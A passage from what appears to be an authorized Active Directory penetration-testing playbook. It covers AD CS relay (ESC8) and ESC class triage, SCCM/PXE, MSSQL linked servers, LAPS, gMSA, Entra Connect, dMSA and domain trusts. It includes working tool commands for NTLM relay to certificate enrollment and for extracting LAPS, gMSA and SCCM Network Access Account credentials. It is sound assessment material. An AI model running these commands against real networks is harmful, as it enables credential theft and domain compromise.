<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-ntlmrelayx -t 'http://&#x3C;ca_fqdn>/certsrv/certfnsh.asp' --adcs --template '&#x3C;template>' -smb2support
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                 |
| --------- | ------------------------------------------------------- |
| relay     | Certipy relay mode.                                     |
| -target   | Enrollment endpoint to which authentication is relayed. |
| –adcs     | Enable AD CS handling in ntlmrelayx.                    |
| –template | Template requested for the relayed identity.            |

**Interpretation**

A certificate issued for a coerced/relayed machine or user becomes credential material and proves an ESC8/related relay path.

**If unsuccessful**

NTLM disabled, EPA/channel binding, enrollment authentication restrictions, unavailable endpoint or template rights may block relay.

**Finding logic**

Coercion + relay to AD CS producing an authentication certificate is typically high/critical, especially for DC machine accounts.

**Next**

* [AD-CERT-01](active-directory-penetration-testing-playbook.md#ad-cert-01)
* Use minimum certificate-auth proof
* Document both coercion source and AD CS destination controls

**Alternative branch**

* Evaluate RPC/ICPR and other relay targets if in scope
* Continue non-relay AD CS template paths

**Reference**

* [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)
* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)

#### 15.1 ESC triage matrix <a href="#id-15-1-esc-triage-matrix" id="id-15-1-esc-triage-matrix"></a>

Treat an ESC label as a hypothesis that still needs its complete prerequisite set. Current Certipy documentation covers ESC1 through ESC17; some classes are direct template/CA misconfigurations while others require graph context, host access, patch state or a second service condition.

| Class | What to validate                                                                                                                                      | Do not stop at                        |
| ----- | ----------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------- |
| ESC1  | Enrollable authentication-capable template + requester-controlled subject/SAN + no blocking issuance requirement                                      | Scanner says ESC1                     |
| ESC2  | Any Purpose/no EKU behavior and whether it can actually lead to authentication or enrollment-agent use                                                | Template EKU alone                    |
| ESC3  | Enrollment Agent template plus a second template accepting on-behalf-of requests                                                                      | Agent template alone                  |
| ESC4  | Current principal can change template security/settings into a dangerous configuration                                                                | Write right without reachable impact  |
| ESC5  | Control over PKI AD objects that changes CA/template trust or security                                                                                | Generic AD write without a PKI effect |
| ESC6  | CA-wide SAN behavior together with current certificate-mapping protections and patch state                                                            | Pre-2022 assumptions                  |
| ESC7  | CA management/officer rights and the concrete action those rights permit                                                                              | Being listed in a CA ACL              |
| ESC8  | Relayable NTLM to HTTP(S) enrollment + a template usable by the relayed identity + endpoint protections                                               | Web Enrollment merely exists          |
| ESC9  | Template omits the SID security extension and the environment’s current strong-mapping behavior still makes that omission exploitable                 | `CT_FLAG_NO_SECURITY_EXTENSION` alone |
| ESC10 | Weak certificate mapping behavior on the authenticating service/DC under the current enforcement configuration                                        | Historical registry defaults          |
| ESC11 | Relayable NTLM to ICPR/RPC enrollment under the actual RPC/interface authentication protections                                                       | RPC enrollment endpoint existence     |
| ESC12 | Specific YubiHSM2/CA-host context in which local CA-server access can reach signing-key functionality                                                 | Generic “HSM in use” observation      |
| ESC13 | Enrollable template uses an issuance-policy OID whose AD object links to a security group and authentication consumes the resulting group semantics   | OID/group link alone                  |
| ESC14 | Weak explicit certificate mapping such as an attacker-controllable `altSecurityIdentities` relationship plus a certificate that satisfies the mapping | Presence of explicit mapping alone    |
| ESC15 | Unpatched CVE-2024-49019 conditions on a Version 1 template where arbitrary Application Policies can be injected and used for a meaningful purpose    | Version 1 template alone              |
| ESC16 | CA globally disables the SID security extension and the authenticating environment’s mapping/binding mode permits useful impersonation                | Missing extension alone               |
| ESC17 | Enrollee-supplied subject on a Server Authentication template plus the additional target-service conditions required for useful server impersonation  | Template flag alone                   |

**Operational rule**

* Preserve Certipy’s exact finding/remarks output and the tool version.
* Verify graph-dependent ESCs with directory ACLs/BloodHound rather than treating a scanner label as complete proof.
* Verify patch-dependent ESCs against the CA/DC patch state and current certificate-mapping enforcement.
* Stop after the minimum certificate/authentication proof needed to demonstrate the privilege boundary.

**Reference**

* [https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)

### 16. SCCM / Configuration Manager <a href="#id-16-sccm-configuration-manager" id="id-16-sccm-configuration-manager"></a>

#### AD-SCCM-01 — SCCM site-system and role discovery <a href="#ad-sccm-01-sccm-site-system-and-role-discovery" id="ad-sccm-01-sccm-site-system-and-role-discovery"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Identify management points, distribution points, site servers and SCCM-related directory objects because management infrastructure often crosses workstation/server trust boundaries.

**Prerequisites**

Authenticated directory access and in-scope Configuration Manager infrastructure or a reason to test for its presence.

**Commands**

_SCCMHunter discovery_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 sccmhunter.py find -u '&#x3C;user>' -p '&#x3C;password>' -d '&#x3C;domain>' -dc-ip '&#x3C;dc_ip>'
</code></pre></td></tr></tbody></table>

_NetExec LDAP search baseline_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M sccm
</code></pre></td></tr></tbody></table>

**Interpretation**

Record SCCM server roles, site code and reachable interfaces. Treat discovered management infrastructure as high-value targets for permission and credential-exposure review.

**If unsuccessful**

No SCCM footprint found through this method; confirm software/host inventory before marking not present.

**Finding logic**

Presence of SCCM is not a finding. Excessive SCCM administrative rights, exposed NAA credentials, unsafe PXE or site-system compromise paths are.

**Next**

* [AD-SCCM-02](active-directory-penetration-testing-playbook.md#ad-sccm-02) — PXE/NAA and role permissions
* Map local admin relationships to SCCM servers

#### AD-SCCM-02 — PXE / Network Access Account exposure <a href="#ad-sccm-02-pxe-network-access-account-exposure" id="ad-sccm-02-pxe-network-access-account-exposure"></a>

**Status:** `CURRENT`

**Entry state:** S0–S1 or S5–S8\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `MEDIUM`

**Goal**

Determine whether SCCM PXE/boot media or configuration exposes reusable Network Access Account or related credential material.

**Prerequisites**

PXE distribution point access or an already acquired variables file. Record whether the workflow requires local broadcast access, direct DP access or filesystem access.

**Commands**

_Inspect installed SCCM tooling_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 sccmhunter.py -h
</code></pre></td></tr></tbody></table>

_PXE-enabled Distribution Point discovery/extraction workflow documented by PXEThief_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 pxethief.py 2 '&#x3C;distribution_point_ip>'
</code></pre></td></tr></tbody></table>

_Extract crackable protected-media material from an already obtained variables file_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>python3 pxethief.py 5 '&#x3C;boot.var>'
</code></pre></td></tr></tbody></table>

Verify the exact mode behavior with the installed PXEThief/PXEThief-derived release before use.

**Interpretation**

Recovered SCCM credential material must be decrypted/cracked as appropriate, then validated and scoped. An NAA often has broad read access but should not be assumed privileged.

**If unsuccessful**

No recoverable PXE/NAA material using the tested path.

**Finding logic**

Recoverable reusable SCCM credentials or insecure PXE configuration is reportable; severity depends on privilege/reuse.

**Next**

* Validate credential
* Search shares/repositories accessible to the NAA
* Re-run BloodHound

**Alternative branch**

* Review SCCM RBAC and site-system local privilege if access exists

**Operational notes**

* PXE/SCCM tooling evolves rapidly; preserve tool version and help output rather than relying on copied historical syntax.

#### 16.1 SCCM decision taxonomy <a href="#id-16-1-sccm-decision-taxonomy" id="id-16-1-sccm-decision-taxonomy"></a>

SCCM/Configuration Manager should be treated as a management-plane trust system rather than as one vulnerability. A useful current taxonomy is the Misconfiguration Manager matrix:

| Class    | Question                                                                                                  | Typical output from the branch |
| -------- | --------------------------------------------------------------------------------------------------------- | ------------------------------ |
| RECON    | What sites, roles, providers, MPs, DPs, site databases and trust relationships exist?                     | `INFORMATION` / `CANDIDATE`    |
| CRED     | Can policy, NAA material, DPAPI, site systems or SCCM data expose reusable credentials?                   | `CREDENTIAL`                   |
| ELEVATE  | Can a client/site relationship or misconfiguration cross a local/domain privilege boundary?               | `PRIMITIVE` / `ACCESS`         |
| EXEC     | Can authorized SCCM functionality execute code on managed systems through an over-privileged identity?    | `ACCESS`                       |
| TAKEOVER | Can control of a site server, site DB, CAS, SMS Provider or another trust edge lead to hierarchy control? | `ATTACK PATH`                  |

Use the current Misconfiguration Manager technique IDs when documenting a precise SCCM weakness; the matrix evolves and individual `CRED-*`, `ELEVATE-*`, `EXEC-*`, `RECON-*` and `TAKEOVER-*` techniques have different prerequisites and remediations. Do not collapse every SCCM issue into “SCCM compromise”.

**Reference**

* [https://github.com/subat0mik/Misconfiguration-Manager](https://github.com/subat0mik/Misconfiguration-Manager)
* [https://github.com/garrettfoster13/sccmhunter](https://github.com/garrettfoster13/sccmhunter)

### 17. MSSQL in an AD attack path <a href="#id-17-mssql-in-an-ad-attack-path" id="id-17-mssql-in-an-ad-attack-path"></a>

#### AD-MSSQL-01 — Discover SQL servers, integrated authentication and linked servers <a href="#ad-mssql-01-discover-sql-servers-integrated-authentication-and-linked-servers" id="ad-mssql-01-discover-sql-servers-integrated-authentication-and-linked-servers"></a>

**Status:** `CURRENT`

**Entry state:** S3–S4\
**Result type:** `ACCESS`\
**Risk of execution:** `LOW`

**Goal**

Identify SQL instances where the domain credential works, determine server/database roles, impersonation and linked-server relationships.

**Prerequisites**

Reachable SQL instance accepting the supplied identity; discovery of a port does not establish a usable login.

**Commands**

_NetExec auth_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc mssql '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>'
</code></pre></td></tr></tbody></table>

_Impacket client_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>impacket-mssqlclient -windows-auth '&#x3C;domain>/&#x3C;user>:&#x3C;password>@&#x3C;target>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter     | Meaning                                               |
| ------------- | ----------------------------------------------------- |
| mssql         | NetExec MSSQL protocol.                               |
| -windows-auth | Use Windows integrated authentication in mssqlclient. |

**Interpretation**

Record SQL login, server roles, `IMPERSONATE` rights and linked servers. SQL access is a separate privilege domain; sysadmin may lead to OS execution if enabled/authorized.

**If unsuccessful**

No SQL access for this credential; do not brute-force databases unless explicitly scoped.

**Finding logic**

Over-privileged SQL logins, unsafe impersonation chains and linked servers crossing security tiers can be reportable.

**Next**

* Enumerate impersonation/linked servers read-only
* Only test command execution if sysadmin/approved and needed to prove impact

**Alternative branch**

* Continue AD CS/trust/ACL paths

**Reference**

* [https://github.com/fortra/impacket](https://github.com/fortra/impacket)
* [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)

#### AD-MSSQL-02 — SQL impersonation and linked-server trust chains <a href="#ad-mssql-02-sql-impersonation-and-linked-server-trust-chains" id="ad-mssql-02-sql-impersonation-and-linked-server-trust-chains"></a>

**Status:** `CURRENT`

**Entry state:** S4 plus SQL access\
**Result type:** `PRIMITIVE`\
**Risk of execution:** `LOW` for enumeration / `HIGH` for OS command execution

**Goal**

Turn a valid SQL login into a graph of SQL security contexts and linked servers, then determine whether a database trust crosses an AD/domain/server privilege boundary.

**Prerequisites**

A working SQL login. Remote execution through a linked server depends on link configuration, mapped security context and RPC OUT for EXEC AT.

**Commands**

_Enumerate linked servers with the current NetExec module_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc mssql '&#x3C;sql_target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M enum_links
</code></pre></td></tr></tbody></table>

_Enumerate impersonation candidates_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc mssql '&#x3C;sql_target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M enum_impersonate
</code></pre></td></tr></tbody></table>

_Read-only query through a specific linked server_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc mssql '&#x3C;sql_target>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M exec_on_link -o LINKED_SERVER='&#x3C;linked_server>' COMMAND='select @@servername'
</code></pre></td></tr></tbody></table>

`@@servername` confirms the destination server, not the effective security identity. Record `SYSTEM_USER`, `ORIGINAL_LOGIN()` and `USER_NAME()` in the relevant SQL context as well. Distinguish server logins from database users; `dbo` is not a server-level sysadmin role.

**Parameters**

* `-M enum_links` — enumerate linked servers configured on the authenticated instance.
* `-M enum_impersonate` — list SQL principals that the current login can impersonate in supported NetExec releases.
* `-M exec_on_link` — execute a SQL query through a chosen linked server.
* `LINKED_SERVER=` — linked server identifier returned by enumeration.
* `COMMAND=` — SQL statement sent through that link; use harmless identity/context queries first.

**Interpretation**

Create a chain such as `DOMAIN\\user → SQL01 login → impersonated login or database-user context → SQL02 linked server → service account/host boundary`. A linked server by itself is not a vulnerability; dangerous inherited context or tier crossing is.

**If unsuccessful**

No usable impersonation/link path for that login. Record tested instances and continue other AD paths.

**Additional evidence**

* source SQL instance
* authenticated Windows/SQL login
* effective server/database role
* impersonatable login(s)
* linked server(s)
* remote execution context from harmless `@@servername`/identity query

**Finding logic**

Report excessive SQL impersonation or linked-server trust when it crosses intended privilege boundaries. Enabling `xp_cmdshell` is configuration-changing and should not be the default proof.

**Next**

* Re-run [AD-MSSQL-01](active-directory-penetration-testing-playbook.md#ad-mssql-01) against newly exposed server contexts
* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) if reusable service-account credentials are obtained
* [AD-LAT-01](active-directory-penetration-testing-playbook.md#ad-lat-01) only when OS execution is explicitly needed and approved

### 18. LAPS and gMSA <a href="#id-18-laps-and-gmsa" id="id-18-laps-and-gmsa"></a>

#### AD-LAPS-01 — Identify principals that can read LAPS passwords <a href="#ad-laps-01-identify-principals-that-can-read-laps-passwords" id="ad-laps-01-identify-principals-that-can-read-laps-passwords"></a>

**Status:** `CURRENT`

**Entry state:** S4 or S7\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Determine whether the owned principal can read Windows LAPS or legacy Microsoft LAPS passwords for computers.

**Prerequisites**

Directory access to computer objects and the appropriate password-read/decryption rights. Windows LAPS encrypted values require more than ordinary attribute readability.

**Commands**

_NetExec LDAP module_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' -M laps
</code></pre></td></tr></tbody></table>

_NetExec host use_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc smb '&#x3C;target>' -d '&#x3C;domain>' -u '&#x3C;reader>' -p '&#x3C;password>' --laps
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                           |
| --------- | --------------------------------------------------------------------------------- |
| -M laps   | Retrieve LAPS values readable by the authenticated account.                       |
| –laps     | Use LAPS-resolved local administrator credentials in supported NetExec protocols. |

Distinguish legacy `ms-Mcs-AdmPwd`, Windows LAPS cleartext JSON (`msLAPS-Password`) and encrypted values (`msLAPS-EncryptedPassword`). Record the managed local account name. Attribute readability does not imply decryption of encrypted Windows LAPS data; the tool must support that path and the principal must be authorized.

**Interpretation**

Each readable local administrator password is a host-scoped credential unless reuse/misconfiguration proves otherwise. Map exactly which principal can read which computer password.

**If unsuccessful**

No readable LAPS values for the current identity.

**Finding logic**

Excessive LAPS read delegation can create lateral-movement paths; LAPS itself is a security control, not a weakness.

**Next**

* Validate only on the matching host
* Map local admin access and privileged sessions
* Re-run graph with newly controlled host

**Reference**

* [https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/laps.py](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/laps.py)

#### AD-GMSA-01 — Read gMSA managed passwords <a href="#ad-gmsa-01-read-gmsa-managed-passwords" id="ad-gmsa-01-read-gmsa-managed-passwords"></a>

**Status:** `CURRENT`

**Entry state:** S4 or S7\
**Result type:** `CREDENTIAL`\
**Risk of execution:** `LOW`

**Goal**

Determine whether the current principal can read `msDS-ManagedPassword` for a group managed service account and derive usable Kerberos/NT credentials.

**Prerequisites**

Readable gMSA objects and effective managed-password retrieval rights, normally exercised over a protected LDAP connection.

**Commands**

_NetExec_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>nxc ldap '&#x3C;dc_fqdn>' -d '&#x3C;domain>' -u '&#x3C;user>' -p '&#x3C;password>' --gmsa
</code></pre></td></tr></tbody></table>

_gMSADumper_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>gMSADumper.py -u '&#x3C;user>' -p '&#x3C;password>' -d '&#x3C;domain>' -l '&#x3C;dc_fqdn>'
</code></pre></td></tr></tbody></table>

**Parameters**

| Parameter | Meaning                                                                                   |
| --------- | ----------------------------------------------------------------------------------------- |
| –gmsa     | Enumerate/read gMSA credentials available to the principal in supported NetExec versions. |
| -l        | LDAP/DC target in gMSADumper versions that use this option; verify installed help.        |

**Interpretation**

Derived managed-password material is a credential for the gMSA. Determine its group memberships, SPNs, local rights and service hosts before using it.

**If unsuccessful**

Current principal cannot read relevant gMSA passwords.

**Finding logic**

Overbroad gMSA read permissions are reportable when the service account has material privilege.

**Next**

* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01)
* [AD-KRB-04](active-directory-penetration-testing-playbook.md#ad-krb-04)/service-account privilege mapping
* BloodHound

#### AD-CONNECT-01 — Entra ID / Azure AD Connect sync-server discovery <a href="#ad-connect-01-entra-id-azure-ad-connect-sync-server-discovery" id="ad-connect-01-entra-id-azure-ad-connect-sync-server-discovery"></a>

**Status:** `CURRENT`

**Entry state:** S4–S5\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW` for discovery / `HIGH` for credential extraction

**Goal**

Identify Microsoft Entra Connect / legacy Azure AD Connect synchronization infrastructure because compromise of a synchronization server can bridge on-premises AD and cloud identity. Do not assume every sync deployment has the same credential material or privilege model; versions and sync modes matter.

**Prerequisites**

Directory inventory or host access to a suspected sync server; establish whether Entra Connect Sync or a different synchronization product is used.

**Directory/host indicators**

* Server naming/description referring to Entra Connect, Azure AD Connect, AADConnect, ADSync or synchronization.
* Windows service `ADSync` on a suspected server.
* `Microsoft Azure AD Sync` / `Microsoft Entra Connect Sync` installation artifacts.
* SQL LocalDB/SQL instance and ADSync configuration associated with the sync engine.
* Directory accounts historically associated with synchronization, while recognizing that naming conventions have changed across versions/deployments.

**Commands on an approved suspected host**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-Service ADSync -ErrorAction SilentlyContinue
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-CimInstance Win32_Service -Filter "Name='ADSync'" | Select-Object Name,State,StartName,PathName
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall\*','HKLM:\SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*' -ErrorAction SilentlyContinue | Where-Object { $_.DisplayName -match 'Entra Connect|Azure AD Connect|Azure AD Sync' } | Select-Object DisplayName,DisplayVersion,InstallLocation
</code></pre></td></tr></tbody></table>

**Interpretation**

Treat the server as a high-value identity-system asset. Determine sync mode, service identity, local administrators, database location and cloud/on-premises privileges before any extraction attempt.

**If unsuccessful**

No sync engine found on the tested host. Continue searching inventory/CMDB/AD descriptions only if hybrid identity is known to be in scope.

**Additional evidence**

* sync server FQDN
* product/version
* ADSync service identity
* local admin principals
* sync mode if known
* cloud tenant identifier if in scope

**Finding logic**

Presence of Entra Connect is not a finding. Weak local administrative boundaries, exposed sync credentials, excessive service-account rights or an attack path from ordinary users into the sync server can be critical.

**Next**

* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) — identify who can administer/log on to the sync server
* [AD-LAT-01](active-directory-penetration-testing-playbook.md#ad-lat-01) — validate access only with authorized credentials
* [AD-CRED-01](active-directory-penetration-testing-playbook.md#ad-cred-01)/[AD-CRED-02](active-directory-penetration-testing-playbook.md#ad-cred-02) only if credential extraction from this identity-system asset is explicitly approved

#### AD-DMSA-01 — Delegated Managed Service Account posture and BadSuccessor-era permissions <a href="#ad-dmsa-01-delegated-managed-service-account-posture-and-badsuccessor-era-permissions" id="ad-dmsa-01-delegated-managed-service-account-posture-and-badsuccessor-era-permissions"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `CANDIDATE`\
**Risk of execution:** `LOW` for read-only inventory

**Goal**

Identify delegated Managed Service Accounts (dMSAs) in Windows Server 2025 environments and review who can create, migrate, link or control them. The 2025 BadSuccessor direct escalation path was assigned CVE-2025-53779 and patched; do not assume an unpatched-era technique applies to a maintained environment.

**Prerequisites**

Directory visibility and DC build/schema inventory. Assess Windows Server 2025 support and patch state even if no existing dMSA is found.

**Commands**

_Read-only Active Directory inventory_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADServiceAccount -Filter * -Properties 'msDS-DelegatedMSAState','msDS-ManagedAccountPrecededByLink','PrincipalsAllowedToRetrieveManagedPassword' | Select-Object Name,ObjectClass,DistinguishedName,'msDS-DelegatedMSAState','msDS-ManagedAccountPrecededByLink',PrincipalsAllowedToRetrieveManagedPassword
</code></pre></td></tr></tbody></table>

_Review ownership and delegated rights on containers/OUs that can host service accounts_

Use the AD: security-descriptor inspection in [AD-ACL-05](active-directory-penetration-testing-playbook.md#ad-acl-05) for each candidate dMSA and its parent container. Include object-creation rights even where the container currently has no dMSA objects.

**Interpretation**

A dMSA object is architecture information. Security relevance comes from effective rights: who can create or modify dMSA objects, control migration/link attributes, retrieve managed credentials, or control the OU/container in which those objects live.

**If unsuccessful**

Absence of existing dMSAs does not by itself exclude a dMSA-creation path. Record DC versions, schema support, patch state and object/container creation rights. Mark the specific historical exploit inapplicable only when its prerequisites are demonstrably absent or patched; assess ordinary delegated control separately.

**Additional evidence**

* dMSA DN/SID
* migration state/link attributes
* password-retrieval principals
* owner/DACL of the dMSA and parent container
* DC build and CVE-2025-53779 patch state where relevant

**Finding logic**

Do not report dMSA deployment itself. Report unintended object/container control, credential-read rights, or an actually reachable escalation path. Treat old BadSuccessor PoCs as version-specific and gated by patch state.

**Next**

* [AD-ACL-01](active-directory-penetration-testing-playbook.md#ad-acl-01) for exact object/container control.
* [AD-AUTH-01](active-directory-penetration-testing-playbook.md#ad-auth-01) only if a reusable service-account credential is legitimately obtained.
* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) for the resulting graph path.

**Reference**

* [https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/delegated-managed-service-accounts/delegated-managed-service-accounts-overview)

### 19. Trusts, domains and forest boundaries <a href="#id-19-trusts-domains-and-forest-boundaries" id="id-19-trusts-domains-and-forest-boundaries"></a>

#### AD-TRUST-01 — Enumerate domain and forest trusts <a href="#ad-trust-01-enumerate-domain-and-forest-trusts" id="ad-trust-01-enumerate-domain-and-forest-trusts"></a>

**Status:** `CURRENT`

**Entry state:** S4\
**Result type:** `INFORMATION`\
**Risk of execution:** `LOW`

**Goal**

Map trust direction, type, transitivity, SID filtering and reachable domains before attempting cross-domain paths.

**Prerequisites**

Authenticated access to trusted-domain objects in each permitted domain and the ActiveDirectory module for the PowerShell examples.

**Commands**

_PowerShell trust inventory — ActiveDirectory module_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADTrust -Filter * -Properties * | Format-List Name,Source,Target,Direction,TrustType,ForestTransitive,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined
</code></pre></td></tr></tbody></table>

_Direct LDAP query — trusted-domain objects are stored below the domain System container_

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>ldapsearch -LLL -x -H 'ldaps://&#x3C;dc_fqdn>' -D '&#x3C;user>@&#x3C;domain>' -W -b 'CN=System,&#x3C;base_dn>' '(objectClass=trustedDomain)' cn flatName trustPartner trustDirection trustType trustAttributes securityIdentifier msDS-SupportedEncryptionTypes
</code></pre></td></tr></tbody></table>

**Parameters and attributes**

* `Get-ADTrust -Filter *` — returns trusted-domain objects visible to the current directory context.
* `-Properties *` — requests non-default trust properties so direction/filtering information is not silently omitted.
* `trustDirection` — direction encoded on the TDO; interpret it from the perspective of the domain that stores the object.
* `trustType` — trust implementation/type, not a privilege level.
* `trustAttributes` — bit field describing properties such as forest-transitive or quarantined behavior.
* `securityIdentifier` — SID of the trusted domain where present.
* `CN=System,<base_dn>` — documented location of trusted-domain objects in the domain naming context.

**Interpretation**

Create a trust matrix. Direction matters: a trust object does not mean the current domain can authenticate everywhere. Record selective authentication and SID filtering.

**If unsuccessful**

No additional trust visible; confirm forest root/child domains through naming contexts/GC.

**Finding logic**

Trust relationships are architectural facts. Weak SID filtering, overbroad cross-trust ACLs or privileged credential reuse become findings.

**Next**

* Collect BloodHound data in each permitted domain
* Search cross-domain ACL/group membership and local admin edges
* If child-domain compromise exists, assess parent escalation prerequisites

**Alternative branch**

* Continue current-domain coverage

#### AD-TRUST-02 — Validate cross-domain and forest attack paths <a href="#ad-trust-02-validate-cross-domain-and-forest-attack-paths" id="ad-trust-02-validate-cross-domain-and-forest-attack-paths"></a>

**Status:** `CURRENT`

**Entry state:** S4–S9\
**Result type:** `ATTACK PATH`\
**Risk of execution:** `LOW` for mapping / `HIGH` for cross-domain escalation proof

**Goal**

Convert a discovered trust into a concrete path: **which identity from which source domain can authenticate to which target resource, under which filtering/authentication constraints, and what effective privilege results?**

**Prerequisites**

Known trust direction, SIDs, filtering and selective-authentication conditions; in-scope source and destination resources.

**Validation order**

1. Establish trust direction from the TDO perspective.
2. Record `SelectiveAuthentication`, SID filtering/quarantine and forest-transitive properties.
3. Collect domain SIDs and privileged group SIDs separately for every domain.
4. Identify cross-domain group membership, foreign-security principals and ACLs.
5. Check `Allowed to Authenticate` where selective authentication is enabled.
6. Validate service access with an existing authorized identity before attempting ticket manipulation.
7. Treat child-to-parent, SIDHistory/ExtraSIDs and ticket-forging techniques as separate high-impact proofs, not assumptions.

**Useful PowerShell inventory**

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADForest | Format-List RootDomain,Domains,GlobalCatalogs,Sites
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADDomain | Format-List DNSRoot,DomainSID,ParentDomain,ChildDomains,PDCEmulator
</code></pre></td></tr></tbody></table>

<i class="fa-regular">:regular:</i>

<table data-header-hidden><thead><tr><th></th><th></th></tr></thead><tbody><tr><td><pre><code>1
</code></pre></td><td><pre><code>Get-ADTrust -Filter * -Properties * | Format-Table Source,Target,Direction,TrustType,ForestTransitive,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined -AutoSize
</code></pre></td></tr></tbody></table>

**Interpretation**

A trust becomes security-relevant when the owned identity can cross it and obtain access/control that violates the intended tier/domain boundary. Record the complete identity translation and authorization edge.

**If unsuccessful**

A trust that exists but does not produce useful authorization for the tested identity remains architecture information, not a finding.

**Additional evidence**

* source/target domain and SIDs
* trust direction/type/attributes
* source identity SID
* target resource/object
* authorization edge/group/ACE
* authentication result
* resulting privilege

**Finding logic**

Report the concrete cross-boundary authorization weakness. Avoid generic findings such as “domain trust exists”.

**Next**

* [AD-BH-02](active-directory-penetration-testing-playbook.md#ad-bh-02) in the target domain/forest
